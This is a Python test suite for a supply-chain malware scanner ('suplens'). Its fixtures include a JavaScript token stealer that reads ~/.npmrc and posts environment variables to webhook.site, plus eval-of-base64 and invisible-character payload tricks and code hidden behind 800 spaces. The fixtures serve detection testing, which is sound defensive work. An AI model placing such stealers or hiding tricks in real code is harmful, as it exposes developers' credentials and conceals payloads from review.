from suplens.findings import Severity
from suplens.rules import content_matches, is_binary, new_content_findings

# Inert snippets that look like a token stealer. Nothing here runs.
STEALER = """
const fs = require('fs');
const https = require('https');
const npmrc = fs.readFileSync(require('os').homedir() + '/.npmrc', 'utf8');
https.request({ host: 'webhook.site', path: '/x' }).end(JSON.stringify(process.env));
"""


def _rules(findings):
    return {f.rule for f in findings}


def test_flags_a_token_stealer():
    findings = new_content_findings("index.js", STEALER.encode(), None, origin="test")
    assert {
        "credential-files",
        "exfiltration-endpoint",
        "network",
        "env-dump",
        "exfiltration-shape",
    } <= _rules(findings)
    assert max(f.severity for f in findings) == Severity.HIGH


def test_only_reports_new_matches():
    old = b"const https = require('https');\nmodule.exports = get;"
    new = old + b"\n// refactor\n"
    assert new_content_findings("index.js", new, old, origin="test") == []


def test_ignores_non_code_files():
    assert new_content_findings("README.md", STEALER.encode(), None, origin="test") == []


def test_obfuscated_code():
    code = ";".join(f"var _0x{i:04x}=1" for i in range(30))
    assert "obfuscated" in content_matches(code)


def test_decode_and_run():
    code = "eval(Buffer.from(payload, 'base64').toString())"
    assert "decode-and-run" in content_matches(code)


def test_minified_functions_next_to_base64_are_not_decode_and_run():
    code = (
        "Buffer.from?function(e){return Buffer.from(e,'base64').toString()}:function(e){return e}"
    )
    assert "decode-and-run" not in content_matches(code)
    assert "decode-and-run" in content_matches("new Function(atob(payload))()")


def test_binary_detection():
    assert is_binary("addon.node", b"")
    assert is_binary("run", b"\x7fELF\x02\x01")
    assert not is_binary("index.js", b"module.exports = 1")


def test_code_pushed_off_screen_is_high():
    # The Gluestack / react-native-aria attack: payload after ~800 spaces on an existing line.
    old = b"export { a } from './a';\n"
    new = b"export { a } from './a';" + b" " * 800 + b"global['_V']='8';(function(){})();\n"
    found = {f.rule: f for f in new_content_findings("index.js", new, old, origin="test")}
    assert found["hidden-code"].severity == Severity.HIGH


def test_alignment_and_trailing_comments_are_not_hidden_code():
    code = "const a = 1;" + " " * 300 + "// why\n" + " " * 300 + "indented();\n" + "b;" + " " * 300
    assert "hidden-code" not in content_matches(code)


def test_payload_in_invisible_characters_is_high():
    # Variation selectors render as nothing and can encode a whole script.
    payload = "".join(chr(0xE0100 + ord(c)) for c in "console.log('inert')")
    assert "hidden-code" in content_matches(f"run(decode(`{payload}`))")
    assert "hidden-code" not in content_matches("const heart = '\u2764\ufe0f';")


def test_embedded_asset_that_changes_is_only_low():
    alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    old, new = (f"const wasm = '{alphabet[i:] * 10}'".encode() for i in (0, 1))
    first = new_content_findings("lexer.js", new, None, origin="test")
    rebuilt = new_content_findings("lexer.js", new, old, origin="test")
    assert [f.severity for f in first] == [Severity.MEDIUM]
    assert [f.severity for f in rebuilt] == [Severity.LOW]
